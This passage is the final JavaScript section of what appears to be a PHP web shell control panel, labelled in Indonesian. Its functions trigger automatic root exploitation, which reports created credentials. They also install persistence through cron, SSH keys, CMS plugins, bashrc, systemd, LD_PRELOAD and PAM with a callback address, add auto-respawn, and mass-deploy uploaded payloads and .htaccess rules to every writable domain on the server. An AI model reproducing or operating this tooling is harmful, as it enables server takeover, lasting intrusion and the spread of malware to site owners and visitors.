style="font-size:12px">'+(x.detail||'').replace(/</g,'&lt;').replace(/\n/g,'<br>')+'</td><td style="font-size:11px;font-family:monospace;background:#111">'+(x.hint||'-').replace(/</g,'&lt;').replace(/\n/g,'<br>')+'</td></tr>'});res.innerHTML=h+'</table>'})}
function runAutoRoot(){var res=document.getElementById('autoroot_result');if(!confirm('Auto-exploit? Bisa crash.'))return;res.innerHTML='⏳ Auto-rooting...';fmJsonReq('?ajax=1',{privesc_root:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}var h='';if(r.root)h+='<div style="padding:12px;background:#00bfff;color:#000;border-radius:6px;margin-bottom:10px;font-weight:bold">🎉 ROOT via <code>'+r.method+'</code></div>';else h+='<div style="padding:12px;background:#ff4444;color:#fff;border-radius:6px;margin-bottom:10px;font-weight:bold">❌ Belum root</div>';if(r.user)h+='<div style="padding:8px;background:#111;border:1px solid #00bfff;border-radius:4px;margin-bottom:10px"><b>User:</b> <code>'+r.user+'</code> <b>Pass:</b> <code>'+r.pass+'</code></div>';if(r.cmd)h+='<div style="padding:8px;background:#111;border:1px solid #00bfff;border-radius:4px;margin-bottom:10px"><code>'+r.cmd.replace(/</g,'&lt;')+'</code></div>';h+='<table class="tool-table"><tr><th>Vector</th><th>Status</th><th>Detail</th></tr>';r.log.forEach(function(x){var color=x.status==='success'?'#00bfff':(x.status==='attempted'?'#ffcc00':'#888');h+='<tr><td><b>'+x.vector+'</b></td><td style="color:'+color+'">'+x.status+'</td><td style="font-size:12px">'+(x.detail||'').replace(/</g,'&lt;').replace(/\n/g,'<br>')+'</td></tr>'});res.innerHTML=h+'</table>'})}

/* PERSISTENCE */
function runPersistence(mode){var res=document.getElementById('persist_result');if(!confirm('Install persistence?'))return;var methods=[];if(mode==='all')methods=['cron','sshkey','wp_plugin','wp_muplugin','joomla_template','bashrc','htaccess','userini','systemd','forward','ldpreload','pam'];else document.querySelectorAll('.pm:checked').forEach(function(c){methods.push(c.value)});if(!methods.length)return alert('Pilih minimal 1');res.innerHTML='⏳ Installing...';var fd=new FormData();fd.append('persistence_install','1');fd.append('callback',document.getElementById('persist_callback').value||'');fd.append('ssh_key',document.getElementById('persist_sshkey').value||'');methods.forEach(function(m){fd.append('methods[]',m)});var xhr=new XMLHttpRequest();xhr.open('POST','?ajax=1',true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');xhr.onreadystatechange=function(){if(xhr.readyState!==4)return;var r;try{r=JSON.parse(xhr.responseText)}catch(e){res.innerHTML='<span style="color:#ff4444">parse</span>';return}if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}renderPersistenceResults(r.results)};xhr.send(fd)}
function renderPersistenceResults(results){var res=document.getElementById('persist_result');var ok=results.filter(function(x){return x.status==='ok'}).length;var fail=results.filter(function(x){return x.status==='failed'}).length;var nr=results.filter(function(x){return x.status==='need_root'}).length;var h='<div style="padding:10px;background:#0a0a0a;border:1px solid #00bfff;border-radius:6px;margin-bottom:10px">✅ '+ok+' ok | ❌ '+fail+' fail | 🔒 '+nr+' need root</div>';h+='<table class="tool-table"><tr><th>Method</th><th>Status</th><th>Path</th><th>Detail</th></tr>';results.forEach(function(x){var color=x.status==='ok'?'#00bfff':(x.status==='need_root'?'#ffcc00':'#ff4444');var icon=x.status==='ok'?'✅':(x.status==='need_root'?'🔒':'❌');h+='<tr><td><b>'+x.method+'</b></td><td style="color:'+color+'">'+icon+' '+x.status+'</td><td style="font-size:11px"><code>'+(x.path||'-').replace(/</g,'&lt;')+'</code></td><td style="font-size:11px">'+(x.detail||'-').replace(/</g,'&lt;').replace(/\n/g,'<br>')+'</td></tr>'});res.innerHTML=h+'</table>'}
function runPersistenceRemove(){var res=document.getElementById('persist_result');if(!confirm('Remove ALL persistence + respawn?'))return;res.innerHTML='...';fmJsonReq('?ajax=1',{persistence_respawn_uninstall:'1'},function(){fmJsonReq('?ajax=1',{persistence_remove:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}var h='<p style="color:#00bfff">🧹 Removed '+r.removed.length+' item(s)</p>';if(r.removed.length)h+='<ul style="font-size:12px;color:#ccc">'+r.removed.map(function(x){return '<li><code>'+x+'</code></li>'}).join('')+'</ul>';res.innerHTML=h})})}
function runRespawn(){var res=document.getElementById('persist_result');if(!confirm('Install auto-respawn?'))return;res.innerHTML='⏳...';fmJsonReq('?ajax=1',{persistence_respawn:'1',respawn_path:document.getElementById('respawn_path').value||''},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}var h='<div style="padding:10px;background:#111;border:1px solid #00bfff;border-radius:6px"><p style="color:#00bfff;font-weight:bold">✅ Auto-Respawn Installed</p><p style="font-size:12px;color:#ccc">Script: <code>'+r.script_path+'</code></p><p style="font-size:12px;color:#ccc">Files: <b>'+r.files_tracked+'</b></p><details style="margin-top:8px"><summary style="cursor:pointer;color:#aaa;font-size:12px">Files list</summary><ul style="font-size:11px;color:#ccc;margin-top:4px">';(r.files||[]).forEach(function(f){h+='<li><code>'+f.replace(/</g,'&lt;')+'</code></li>'});h+='</ul></details></div>';res.innerHTML=h})}
function runRespawnRemove(){var res=document.getElementById('persist_result');if(!confirm('Remove auto-respawn?'))return;res.innerHTML='...';fmJsonReq('?ajax=1',{persistence_respawn_uninstall:'1'},function(r){res.innerHTML='<p style="color:#00bfff">✅ Removed.</p>'})}

/* TEBAR */
function tebarPreview(){var res=document.getElementById('tebar_result');res.innerHTML='Scanning...';fmJsonReq('?ajax=1',{mass_tebar_targets:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.targets.length){res.innerHTML='<span style="color:#ffcc00">⚠️ Tidak ada domain writable.</span>';return}var h='<div style="padding:8px;background:#0a0a0a;border:1px solid #00bfff;border-radius:4px;margin-bottom:10px">📊 <b>'+r.targets.length+'</b> target</div>';h+='<table class="tool-table"><tr><th>Domain</th><th>Path</th><th>CMS</th></tr>';r.targets.forEach(function(t){var cmsIcon=t.cms==='wordpress'?'🔵 WP':(t.cms==='joomla'?'🟠 Joomla':'🌐');h+='<tr><td><code>'+t.domain+'</code></td><td style="font-size:11px">'+t.path.replace(/</g,'&lt;')+'</td><td>'+cmsIcon+'</td></tr>'});res.innerHTML=h+'</table>'})}
function tebarExec(){var res=document.getElementById('tebar_result');if(!confirm('Yakin tebar ke SEMUA domain?'))return;var fileInput=document.getElementById('tebar_file'),content=document.getElementById('tebar_content').value,mode=document.querySelector('input[name="tebar_mode"]:checked').value;if(!fileInput.files.length&&!content){alert('Pilih file atau tempel konten');return}res.innerHTML='⏳ Menebar...';var fd=new FormData();fd.append('mass_tebar_exec','1');fd.append('tebar_mode',mode);if(fileInput.files.length){fd.append('tebar_file',fileInput.files[0]);fd.append('tebar_filename',fileInput.files[0].name)}else{fd.append('tebar_content',content);fd.append('tebar_filename','payload.txt')}var xhr=new XMLHttpRequest();xhr.open('POST','?ajax=1',true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');xhr.onreadystatechange=function(){if(xhr.readyState!==4)return;var r;try{r=JSON.parse(xhr.responseText)}catch(e){res.innerHTML='<span style="color:#ff4444">parse</span>';return}if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}var h='<div style="padding:10px;background:#0a0a0a;border:1px solid #00bfff;border-radius:6px;margin-bottom:10px">✅ <b style="color:#00bfff">'+r.ok_count+' OK</b> | ❌ <b style="color:#ff4444">'+r.fail_count+' FAIL</b> | 📊 '+r.total+'</div>';h+='<table class="tool-table"><tr><th>#</th><th>Status</th><th>Domain</th><th>URL</th></tr>';r.results.forEach(function(x,i){var color=x.status==='ok'?'#00bfff':'#ff4444';var icon=x.status==='ok'?'✅':'❌';h+='<tr><td>'+(i+1)+'</td><td style="color:'+color+'">'+icon+'</td><td><b>'+x.domain+'</b></td><td>';if(x.status==='ok')h+='<a href="'+x.url+'" target="_blank" style="color:#00bfff;font-family:monospace;font-size:12px">'+x.url+'</a>';else h+='<span style="color:#ff4444">'+x.pesan+'</span>';h+='</td></tr>'});res.innerHTML=h+'</table>';var urls=r.results.filter(function(x){return x.status==='ok'}).map(function(x){return x.url});if(urls.length)res.innerHTML+='<div style="margin-top:10px"><button class="btn" onclick="navigator.clipboard.writeText(\''+urls.join('\\n').replace(/'/g,"\\'")+'\')">📋 Copy Semua URL ('+urls.length+')</button></div>'};xhr.send(fd)}

/* HTACCESS */
function htLoadPresets(){fmJsonReq('?ajax=1',{htaccess_presets:'1'},function(r){if(!r.ok)return;var el=document.getElementById('ht_presets'),h='';for(var key in r.presets){var p=r.presets[key];h+='<button type="button" class="btn" style="text-align:left;font-size:12px;padding:8px" onclick="htUsePreset(\''+key+'\')">'+p.label+'</button>'}el.innerHTML=h;window.__htPresets=r.presets})}
function htUsePreset(key){if(!window.__htPresets||!window.__htPresets[key])return;var p=window.__htPresets[key],selfName=<?= json_encode(basename(__FILE__)) ?>;document.getElementById('ht_content').value=p.content.replace(/__SELF__/g,selfName.replace(/[.*+?^${}()|[\]\\]/g,'\\$&'));document.getElementById('ht_hint').textContent=p.hint||'';document.getElementById('ht_content').focus()}
function htPreview(){var res=document.getElementById('ht_result');res.innerHTML='Scanning...';fmJsonReq('?ajax=1',{mass_tebar_targets:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.targets.length){res.innerHTML='<span style="color:#ffcc00">⚠️ Tidak ada domain writable.</span>';return}var h='<div style="padding:8px;background:#0a0a0a;border:1px solid #00bfff;border-radius:4px;margin-bottom:10px">📊 <b>'+r.targets.length+'</b> target</div>';h+='<table class="tool-table"><tr><th>Domain</th><th>Path</th></tr>';r.targets.forEach(function(t){h+='<tr><td><code>'+t.domain+'</code></td><td style="font-size:11px">'+t.path.replace(/</g,'&lt;')+'</td></tr>'});res.innerHTML=h+'</table>'})}
function htExec(){var res=document.getElementById('ht_result'),content=document.getElementById('ht_content').value,mode=document.getElementById('ht_mode').value;if(!content.trim())return alert('Konten kosong');if(mode==='replace'&&!confirm('⚠️ Mode REPLACE hapus existing!\n\nYakin?'))return;if(!confirm('Tebar .htaccess ke SEMUA domain?'))return;res.innerHTML='⏳ Menebar...';fmJsonReq('?ajax=1',{htaccess_exec:'1',ht_content:content,ht_mode:mode},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}var h='<div style="padding:10px;background:#0a0a0a;border:1px solid #00bfff;border-radius:6px;margin-bottom:10px">✅ <b style="color:#00bfff">'+r.ok_count+' OK</b> | ❌ <b style="color:#ff4444">'+r.fail_count+' FAIL</b> | 📊 '+r.total+'</div>';h+='<table class="tool-table"><tr><th>#</th><th>Status</th><th>Domain</th><th>Backup</th></tr>';r.results.forEach(function(x,i){var color=x.status==='ok'?'#00bfff':'#ff4444',icon=x.status==='ok'?'✅':'❌';h+='<tr><td>'+(i+1)+'</td><td style="color:'+color+'">'+icon+'</td><td><b>'+x.domain+'</b></td><td style="font-size:11px">'+(x.backup?'💾 '+x.backup.split('/').pop():'-')+'</td></tr>'});res.innerHTML=h+'</table>'})}
</script>
</body>
</html>






